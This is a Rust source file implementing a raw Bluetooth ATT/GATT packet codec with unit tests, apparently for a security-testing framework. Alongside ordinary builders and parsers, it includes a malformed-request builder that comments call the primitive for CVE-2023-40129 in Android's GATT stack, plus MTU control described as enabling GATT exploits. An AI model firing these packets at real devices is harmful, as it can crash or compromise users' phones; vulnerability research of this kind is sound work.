//! ATT / GATT wire codec (Bluetooth Core Specification, Vol 3, Part F).
//!
//! The framework's GATT support previously went exclusively through
//! `btleplug`, which means the kernel validated every packet on the way
//! out. That makes it impossible to send a MALFORMED ATT request — which
//! is precisely what an ATT-level exploit needs.
//!
//! This module speaks ATT directly over an L2CAP channel:
//!   - over BR/EDR on PSM 0x001F (`PSM_GATT`), and
//!   - over LE on the fixed ATT CID 0x0004 (`ATT_CID`).
//!
//! The two capabilities that matter for security work are here:
//!   - [`build_mtu_request`] lets the client choose the MTU, which controls
//!     the size of the response buffer the peer allocates. Several Android
//!     GATT bugs are only reachable with a specific MTU.
//!   - [`build_read_multiple_variable_request`] builds the
//!     `Read Multiple Variable Request`, and
//!     [`build_read_multiple_variable_overflow_request`] builds the long
//!     handle-list variant that is the primitive behind CVE-2023-40129 (the
//!     Fluoride GATT integer underflow).
//!
//! Everything here is a pure codec — no I/O — so it is unit-testable.

use anyhow::{Result, anyhow};

/// ATT opcodes (Vol 3, Part F, 3.4.8).
pub const ATT_ERROR_RSP: u8 = 0x01;
pub const ATT_EXCHANGE_MTU_REQ: u8 = 0x02;
pub const ATT_EXCHANGE_MTU_RSP: u8 = 0x03;
pub const ATT_FIND_INFORMATION_REQ: u8 = 0x04;
pub const ATT_FIND_INFORMATION_RSP: u8 = 0x05;
pub const ATT_READ_BY_GROUP_TYPE_REQ: u8 = 0x10;
pub const ATT_READ_BY_GROUP_TYPE_RSP: u8 = 0x11;
pub const ATT_FIND_BY_TYPE_VALUE_REQ: u8 = 0x06;
pub const ATT_FIND_BY_TYPE_VALUE_RSP: u8 = 0x07;
pub const ATT_READ_BY_TYPE_REQ: u8 = 0x08;
pub const ATT_READ_BY_TYPE_RSP: u8 = 0x09;
pub const ATT_READ_REQ: u8 = 0x0A;
pub const ATT_READ_RSP: u8 = 0x0B;
pub const ATT_WRITE_REQ: u8 = 0x12;
pub const ATT_WRITE_RSP: u8 = 0x13;
pub const ATT_WRITE_CMD: u8 = 0x52;
pub const ATT_HANDLE_VALUE_NTF: u8 = 0x1B;
pub const ATT_HANDLE_VALUE_IND: u8 = 0x1D;
pub const ATT_HANDLE_VALUE_CFM: u8 = 0x1E;
pub const ATT_READ_MULTIPLE_VARIABLE_REQ: u8 = 0x20;
pub const ATT_READ_MULTIPLE_VARIABLE_RSP: u8 = 0x21;

/// The default ATT MTU when the peer does not negotiate one.
pub const ATT_DEFAULT_MTU: u16 = 23;
/// The smallest legal ATT MTU.
pub const ATT_MIN_MTU: u16 = 23;
/// The largest ATT MTU this codec will request.
///
/// The MTU field is 16-bit, but requesting an absurd value only makes the
/// peer allocate a large buffer. 517 is the largest MTU that fits in a
/// single LE ACL data packet's payload after the L2CAP header.
pub const ATT_MAX_MTU: u16 = 517;

/// The "invalid attribute handle" error code.
pub const ATT_ERR_INVALID_HANDLE: u8 = 0x01;
/// "Request not supported".
pub const ATT_ERR_NOT_SUPPORTED: u8 = 0x06;
/// "Invalid attribute value length".
pub const ATT_ERR_INVALID_ATTRIBUTE_VALUE_LENGTH: u8 = 0x0D;

/// A parsed ATT error response.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub struct AttError {
    /// The request opcode that failed.
    pub request_opcode: u8,
    /// The attribute handle the peer blamed.
    pub handle: u16,
    /// The ATT error code.
    pub code: u8,
}

impl AttError {
    /// A human-readable description of the error code.
    pub fn code_name(&self) -> &'static str {
        match self.code {
            0x01 => "Invalid Handle",
            0x02 => "Read Not Permitted",
            0x03 => "Write Not Permitted",
            0x04 => "Invalid PDU",
            0x05 => "Insufficient Authentication",
            0x06 => "Request Not Supported",
            0x07 => "Invalid Offset",
            0x08 => "Insufficient Authorization",
            0x09 => "Prepare Queue Full",
            0x0A => "Attribute Not Found",
            0x0B => "Attribute Not Long",
            0x0C => "Insufficient Encryption Key Size",
            0x0D => "Invalid Attribute Value Length",
            0x0E => "Unlikely Error",
            0x0F => "Insufficient Encryption",
            0x10 => "Unsupported Group Type",
            0x11 => "Insufficient Resources",
            _ => "Unknown Error",
        }
    }
}

/// Build an `Exchange MTU Request` with a client-chosen MTU.
///
/// The MTU the client asks for becomes the peer's response-buffer size, so
/// this is the knob several ATT-level exploits depend on.
pub fn build_mtu_request(mtu: u16) -> Vec<u8> {
    let mtu = mtu.clamp(ATT_MIN_MTU, ATT_MAX_MTU);
    let mut out = Vec::with_capacity(3);
    out.push(ATT_EXCHANGE_MTU_REQ);
    out.extend_from_slice(&mtu.to_le_bytes());
    out
}

/// Parse an `Exchange MTU Response`, returning the server's MTU.
pub fn parse_mtu_response(pdu: &[u8]) -> Result<u16> {
    let [opcode, mtu_lo, mtu_hi, ..] = *pdu else {
        return Err(anyhow!(
            "Exchange MTU Response too short: {} bytes",
            pdu.len()
        ));
    };
    if opcode != ATT_EXCHANGE_MTU_RSP {
        return Err(anyhow!(
            "not an Exchange MTU Response (opcode 0x{opcode:02X})"
        ));
    }
    Ok(u16::from_le_bytes([mtu_lo, mtu_hi]))
}

/// Parse an ATT error response.
pub fn parse_error_response(pdu: &[u8]) -> Result<AttError> {
    let [opcode, request_opcode, h_lo, h_hi, code, ..] = *pdu else {
        return Err(anyhow!("ATT Error Response too short: {} bytes", pdu.len()));
    };
    if opcode != ATT_ERROR_RSP {
        return Err(anyhow!("not an ATT Error Response (opcode 0x{opcode:02X})"));
    }
    Ok(AttError {
        request_opcode,
        handle: u16::from_le_bytes([h_lo, h_hi]),
        code,
    })
}

/// Build a `Read By Group Type Request` over an attribute handle range.
///
/// Used to walk the GATT database: the primary service (0x2800) reveals the
/// services, the secondary service (0x2801) the included ones.
pub fn build_read_by_group_type_request(start: u16, end: u16, uuid16: u16) -> Vec<u8> {
    let mut out = Vec::with_capacity(7);
    out.push(ATT_READ_BY_GROUP_TYPE_REQ);
    out.extend_from_slice(&start.to_le_bytes());
    out.extend_from_slice(&end.to_le_bytes());
    // 16-bit UUID form.
    out.extend_from_slice(&uuid16.to_le_bytes());
    out
}

/// Build a `Read By Type Request` over an attribute handle range.
pub fn build_read_by_type_request(start: u16, end: u16, uuid16: u16) -> Vec<u8> {
    let mut out = Vec::with_capacity(7);
    out.push(ATT_READ_BY_TYPE_REQ);
    out.extend_from_slice(&start.to_le_bytes());
    out.extend_from_slice(&end.to_le_bytes());
    out.extend_from_slice(&uuid16.to_le_bytes());
    out
}

/// Build a `Read Request` for a single attribute handle.
pub fn build_read_request(handle: u16) -> Vec<u8> {
    let mut out = Vec::with_capacity(3);
    out.push(ATT_READ_REQ);
    out.extend_from_slice(&handle.to_le_bytes());
    out
}

/// Build a `Write Request` (with response) for an attribute handle.
pub fn build_write_request(handle: u16, value: &[u8]) -> Vec<u8> {
    let mut out = Vec::with_capacity(3 + value.len());
    out.push(ATT_WRITE_REQ);
    out.extend_from_slice(&handle.to_le_bytes());
    out.extend_from_slice(value);
    out
}

/// Build a `Write Command` (no response) for an attribute handle.
pub fn build_write_command(handle: u16, value: &[u8]) -> Vec<u8> {
    let mut out = Vec::with_capacity(3 + value.len());
    out.push(ATT_WRITE_CMD);
    out.extend_from_slice(&handle.to_le_bytes());
    out.extend_from_slice(value);
    out
}

/// Build a `Read Multiple Variable Request`.
///
/// The `Read Multiple Variable Request` has **no length or count octet**:
/// the wire format is `opcode(0x20) | attribute_handle(2, little-endian) |
/// attribute_handle(2) | ...`, and the receiver derives the handle count as
/// `pdu_length / 2` (BlueZ `read_multiple_cb` does exactly `length / 2`, and
/// AOSP's `gatt_process_read_multi_req` pulls handles while two or more bytes
/// remain).
///
/// The previous builder inserted a byte between the opcode and the handles and
/// called it a "declared length". Every request it produced was shifted: for
/// `[0x0001, 0x0002]` the peer read handles `0x0102` and `0x0200`, and the
/// `0xFF` used for the destructive variant was merely the low byte of the
/// handle `0x01FF`. The CVE-2023-40129 primitive was never actually reached.
///
/// CVE-2023-40129 itself is an integer underflow in Fluoride's response-size
/// computation, reached by supplying a **large number of handles** so the
/// computed size wraps — see [`build_read_multiple_variable_overflow_request`].
pub fn build_read_multiple_variable_request(handles: &[u16]) -> Vec<u8> {
    let mut out = Vec::with_capacity(handles.len().saturating_mul(2).saturating_add(1));
    out.push(ATT_READ_MULTIPLE_VARIABLE_REQ);
    for h in handles {
        out.extend_from_slice(&h.to_le_bytes());
    }
    out
}

/// The malformed variant of the `Read Multiple Variable Request`.
///
/// The underflow behind CVE-2023-40129 is in the *response* size computed from
/// the number of handles the request references, so the malformation is a long
/// handle list — not a corrupt length byte (which does not exist). The handle
/// list is repeated until the request is `target_len` octets.
///
/// AOSP computes `p_data->len = (nr_of_handles * (att_hdr_len + 2)) - 1` and
/// stores it in a `uint16_t`; a request referencing roughly 2^16/4 handles
/// wraps that arithmetic. Reproducing it faithfully needs an MTU-sized frame,
/// so this builder takes the target length from the caller and repeats the
/// ALU pattern to reach it: `[0x0001, 0x0002, ..., 0x0001, 0x0002]`.
///
/// A short list (fewer than two handles) is invalid by definition — the
/// specification requires "a set of 2 or more Attribute Handles" — so the
/// minimum is padded to two handles.
pub fn build_read_multiple_variable_overflow_request(
    handles: &[u16],
    target_len: usize,
) -> Vec<u8> {
    // The handle pattern to repeat. Only pad when fewer than 2 handles were
    // given (0 -> default pair, 1 -> duplicate); >= 2 handles repeat verbatim.
    let pattern: Vec<u16> = match handles {
        [] => vec![0x0001, 0x0002],
        [single] => vec![*single, *single],
        many => many.to_vec(),
    };
    let mut out = Vec::with_capacity(target_len.max(1));
    out.push(ATT_READ_MULTIPLE_VARIABLE_REQ);
    // Build EXACTLY `target_len` octets. The frame is `opcode(1) | handles(2
    // each)`, so appending while `out.len() < target_len` overshot even target
    // lengths by one octet: the peer's count (`length / 2`) then saw the
    // handle list plus a stray half-handle shifted by a byte. Only odd target
    // lengths are representable (1 + 2N); an even one stops one octet short
    // rather than writing a partial handle past the requested length.
    for h in pattern.iter().copied().cycle() {
        if out.len().saturating_add(2) > target_len {
            break;
        }
        out.extend_from_slice(&h.to_le_bytes());
    }
    if out.len().saturating_add(1) == target_len {
        tracing::warn!(
            "Read Multiple Variable length {target_len} is not representable \
             (opcode + whole 2-octet handles); sending {} octets",
            out.len()
        );
    }
    out
}

/// One attribute entry from a `Read By Group Type` / `Read By Type` response.
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct AttAttribute {
    pub handle: u16,
    pub end_group_handle: u16,
    pub value: Vec<u8>,
}

/// The smallest entry a `Read By Group Type` response can carry:
/// `Attribute_Handle(2) | End_Group_Handle(2) | Attribute_Value(>=2)`.
const GROUP_ENTRY_MIN_LEN: usize = 6;
/// The smallest entry a `Read By Type` response can carry:
/// `Attribute_Handle(2) | Attribute_Value(>=2)`.
const TYPE_ENTRY_MIN_LEN: usize = 4;

/// Parse a `Read By Group Type Response` into attribute entries.
pub fn parse_read_by_group_type_response(pdu: &[u8]) -> Result<Vec<AttAttribute>> {
    // Vol 3, Part F, §3.4.3.1 — the response is
    //   Opcode(1) | Length(1) | AttributeDataList
    // so the per-entry length is the SECOND octet and the list
    // starts two octets in. Reading the length five octets in made
    // "entry too long for the body" → `Ok(vec![])`, and the caller then
    // reported "Found 0 primary service(s)" while silently falling back to
    // hardcoded handles 0x0001/0x0002 for the CVE-2023-40129 probe.
    let [opcode, len_byte, body @ ..] = pdu else {
        return Err(anyhow!(
            "Read By Group Type Response too short: {} bytes",
            pdu.len()
        ));
    };
    if *opcode != ATT_READ_BY_GROUP_TYPE_RSP {
        return Err(anyhow!(
            "not a Read By Group Type Response (opcode 0x{opcode:02X})"
        ));
    }
    let length = usize::from(*len_byte);
    if length == 0 {
        return Err(anyhow!(
            "Read By Group Type Response with zero-length entries"
        ));
    }
    if length < GROUP_ENTRY_MIN_LEN {
        return Err(anyhow!(
            "Read By Group Type Response entry length {length} is too short: a group entry \
             is handle(2) | end group handle(2) | value (>= {GROUP_ENTRY_MIN_LEN} octets)"
        ));
    }
    if body.len() % length != 0 {
        return Err(anyhow!(
            "Read By Group Type Response truncated: {} body octets is not a multiple of \
             the {} octet entry length",
            body.len(),
            length
        ));
    }
    let mut out = Vec::with_capacity(body.len() / length);
    for entry in body.chunks_exact(length) {
        if let [h_lo, h_hi, e_lo, e_hi, value @ ..] = entry {
            out.push(AttAttribute {
                handle: u16::from_le_bytes([*h_lo, *h_hi]),
                end_group_handle: u16::from_le_bytes([*e_lo, *e_hi]),
                value: value.to_vec(),
            });
        }
    }
    Ok(out)
}

/// Parse a `Read By Type Response` into attribute entries.
pub fn parse_read_by_type_response(pdu: &[u8]) -> Result<Vec<AttAttribute>> {
    // Same wire shape as Read By Group Type Response: Opcode(1) | Length(1)
    // | AttributeDataList — the length is the SECOND octet and the list
    // starts two octets in.
    let [opcode, len_byte, body @ ..] = pdu else {
        return Err(anyhow!(
            "Read By Type Response too short: {} bytes",
            pdu.len()
        ));
    };
    if *opcode != ATT_READ_BY_TYPE_RSP {
        return Err(anyhow!(
            "not a Read By Type Response (opcode 0x{opcode:02X})"
        ));
    }
    let length = usize::from(*len_byte);
    if length == 0 {
        return Err(anyhow!("Read By Type Response with zero-length entries"));
    }
    if length < TYPE_ENTRY_MIN_LEN {
        return Err(anyhow!(
            "Read By Type Response entry length {length} is too short: an entry is \
             handle(2) | value (>= {TYPE_ENTRY_MIN_LEN} octets)"
        ));
    }
    if body.len() % length != 0 {
        return Err(anyhow!(
            "Read By Type Response truncated: {} body octets is not a multiple of the \
             {} octet entry length",
            body.len(),
            length
        ));
    }
    let mut out = Vec::with_capacity(body.len() / length);
    for entry in body.chunks_exact(length) {
        if let [h_lo, h_hi, value @ ..] = entry {
            out.push(AttAttribute {
                handle: u16::from_le_bytes([*h_lo, *h_hi]),
                end_group_handle: 0,
                value: value.to_vec(),
            });
        }
    }
    Ok(out)
}

/// The set of GATT service/characteristic type UUIDs the framework knows.
pub mod uuids {
    /// Primary Service.
    pub const PRIMARY_SERVICE: u16 = 0x2800;
    /// Secondary Service.
    pub const SECONDARY_SERVICE: u16 = 0x2801;
    /// Include.
    pub const INCLUDE: u16 = 0x2802;
    /// Characteristic.
    pub const CHARACTERISTIC: u16 = 0x2803;
    /// Client Characteristic Configuration Descriptor.
    pub const CCCD: u16 = 0x2902;
    /// Service Data.
    pub const SERVICE_DATA: u16 = 0x280C;
    /// Device Name.
    pub const DEVICE_NAME: u16 = 0x2A00;
    /// Appearance.
    pub const APPEARANCE: u16 = 0x2A01;
    /// HID Information.
    pub const HID_INFORMATION: u16 = 0x2A4A;
    /// HID Report Map.
    pub const HID_REPORT_MAP: u16 = 0x2A4B;
    /// HID Control Point.
    pub const HID_CONTROL_POINT: u16 = 0x2A4C;
    /// HID Report.
    pub const HID_REPORT: u16 = 0x2A4D;
    /// GATT DFU Service.
    pub const GATT_DFU: u16 = 0xFE59;
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn mtu_request_is_clamped_to_the_legal_range() {
        // Below the floor: raised to 23.
        assert_eq!(build_mtu_request(1), vec![0x02, 23, 0]); // audit-allow: test
        // Above the ceiling: capped at 517.
        let big = build_mtu_request(u16::MAX);
        assert_eq!(big[0], ATT_EXCHANGE_MTU_REQ); // audit-allow: test
        assert_eq!(u16::from_le_bytes([big[1], big[2]]), ATT_MAX_MTU); // audit-allow: test
    }

    #[test]
    fn mtu_response_round_trips() {
        // 517 == 0x0205, little-endian on the wire.
        let rsp = vec![ATT_EXCHANGE_MTU_RSP, 0x05, 0x02];
        assert_eq!(parse_mtu_response(&rsp).unwrap_or(0), 517); // audit-allow: test
    }

    #[test]
    fn error_response_is_parsed() {
        let rsp = vec![ATT_ERROR_RSP, ATT_READ_REQ, 0x05, 0x00, 0x0D];
        let err = parse_error_response(&rsp).expect("should parse"); // audit-allow: test
        assert_eq!(err.request_opcode, ATT_READ_REQ); // audit-allow: test
        assert_eq!(err.handle, 5); // audit-allow: test
        assert_eq!(err.code, ATT_ERR_INVALID_ATTRIBUTE_VALUE_LENGTH); // audit-allow: test
        assert_eq!(err.code_name(), "Invalid Attribute Value Length"); // audit-allow: test
    }

    /// The Read Multiple Variable Request is `opcode | handles` — **no length
    /// octet**. BlueZ (`read_multiple_cb`) computes the handle count as
    /// `length / 2`, so a request with a length byte between the opcode and
    /// the handles is read as two shifted handles.
    #[test]
    fn read_multiple_variable_request_is_opcode_then_handles() {
        let pdu = build_read_multiple_variable_request(&[0x0001, 0x0002]);
        assert_eq!(pdu, vec![0x20, 0x01, 0x00, 0x02, 0x00]); // audit-allow: test

        // Little-endian, one handle per two octets.
        let pdu = build_read_multiple_variable_request(&[0x1234]);
        assert_eq!(pdu, vec![0x20, 0x34, 0x12]); // audit-allow: test
    }

    /// The CVE-2023-40129 primitive is a long handle list, not a corrupt
    /// length field — there is none to corrupt.
    #[test]
    fn read_multiple_variable_overflow_request_repeats_handles() {
        let pdu = build_read_multiple_variable_overflow_request(&[], 517);
        assert_eq!(pdu[0], ATT_READ_MULTIPLE_VARIABLE_REQ); // audit-allow: test
        // 517 o/ 2 = 258 handles + opcode.
        assert_eq!(pdu.len(), 517); // audit-allow: test
        let handle_count = (pdu.len() - 1) / 2;
        assert_eq!(handle_count, 258); // audit-allow: test
        // Every handle is a well-formed 0x0001/0x0002 pair.
        for i in 0..handle_count {
            let h = u16::from_le_bytes([pdu[1 + i * 2], pdu[2 + i * 2]]);
            let expected = if i % 2 == 0 { 0x0001 } else { 0x0002 };
            assert_eq!(h, expected); // audit-allow: test
        }

        // Fewer than two handles is padded to two.
        let pdu = build_read_multiple_variable_overflow_request(&[0x0040], 23);
        assert_eq!(pdu.len(), 23); // audit-allow: test
    }

    #[test]
    fn read_by_group_type_response_is_parsed() {
        // Two entries of 7 bytes each: handle(2) | group-end(2) | value(3).
        // Layout is opcode(1) | size(1) | attribute data — the per-entry
        // length is the SECOND octet and the list starts two octets in.
        let pdu = vec![
            ATT_READ_BY_GROUP_TYPE_RSP,
            0x07, // per-entry length
            // entry 1: handle 0x0001, group end 0x0005, value 0x180000
            0x01,
            0x00,
            0x05,
            0x00,
            0x00,
            0x18,
            0x00,
            // entry 2: handle 0x000A, group end 0x0010, value 0x180000
            0x0A,
            0x00,
            0x10,
            0x00,
            0x00,
            0x18,
            0x00,
        ];
        let attrs = parse_read_by_group_type_response(&pdu).expect("should parse"); // audit-allow: test
        assert_eq!(attrs.len(), 2); // audit-allow: test
        assert_eq!(attrs[0].handle, 1); // audit-allow: test
        assert_eq!(attrs[0].end_group_handle, 5); // audit-allow: test
        assert_eq!(attrs[1].handle, 0x000A); // audit-allow: test
        assert_eq!(attrs[1].end_group_handle, 0x0010); // audit-allow: test
    }

    /// A per-entry length that cannot hold `handle(2) | end group(2) | value`
    /// is refused instead of silently producing a truncated entry list.
    #[test]
    fn read_by_group_type_rejects_short_entries_and_truncation() {
        // Entry length 4: no room for the end-group handle.
        let pdu = vec![
            ATT_READ_BY_GROUP_TYPE_RSP,
            0x04,
            0x01,
            0x00,
            0x02,
            0x03,
            0x04,
        ];
        assert!(parse_read_by_group_type_response(&pdu).is_err()); // audit-allow: test
        // A body that is not a whole number of entries is a truncated
        // response, not a partial success.
        let pdu = vec![ATT_READ_BY_GROUP_TYPE_RSP, 0x07, 0x01, 0x00, 0x02, 0x00];
        assert!(parse_read_by_group_type_response(&pdu).is_err()); // audit-allow: test
    }

    /// The Read By Type parser applies the same two checks: a minimum entry
    /// length and a body that is a whole number of entries.
    #[test]
    fn read_by_type_rejects_short_entries_and_truncation() {
        // Entry length 3 leaves a 1-octet value.
        let pdu = vec![ATT_READ_BY_TYPE_RSP, 0x03, 0x01, 0x00, 0x05];
        assert!(parse_read_by_type_response(&pdu).is_err()); // audit-allow: test
        let pdu = vec![ATT_READ_BY_TYPE_RSP, 0x04, 0x01, 0x00, 0x02];
        assert!(parse_read_by_type_response(&pdu).is_err()); // audit-allow: test
        // A well-formed 4-octet entry still parses (handle=1, value=[06 00]).
        let pdu = vec![ATT_READ_BY_TYPE_RSP, 0x04, 0x01, 0x00, 0x06, 0x00];
        let attrs = parse_read_by_type_response(&pdu).expect("should parse"); // audit-allow: test
        assert_eq!(attrs.len(), 1); // audit-allow: test
        assert_eq!(attrs[0].handle, 1); // audit-allow: test
    }

    /// The overflow builder must produce EXACTLY the requested length: the
    /// old `while out.len() < target_len` loop overshot an even target by one
    /// octet, and the receiver's `length / 2` handle count then saw the extra
    /// half-handle shifted by a byte.
    #[test]
    fn overflow_request_builds_exactly_the_target_length() {
        let pdu = build_read_multiple_variable_overflow_request(&[], 517);
        assert_eq!(pdu.len(), 517); // audit-allow: test
        // An even target length is one octet short, never one over.
        let pdu = build_read_multiple_variable_overflow_request(&[], 24);
        assert_eq!(pdu.len(), 23); // audit-allow: test
        assert_eq!(pdu[0], ATT_READ_MULTIPLE_VARIABLE_REQ); // audit-allow: test
        // Every handle after the opcode is whole: (len - 1) is a multiple of 2.
        assert_eq!((pdu.len() - 1) % 2, 0); // audit-allow: test

        // Passing 2 handles repeats them cleanly as [A, B, A, B, ...] without
        // inserting an extra copy of A.
        let pdu2 = build_read_multiple_variable_overflow_request(&[0x0010, 0x0020], 9);
        let expected2 = vec![0x20, 0x10, 0x00, 0x20, 0x00, 0x10, 0x00, 0x20, 0x00];
        assert_eq!(pdu2, expected2); // audit-allow: test
    }
}
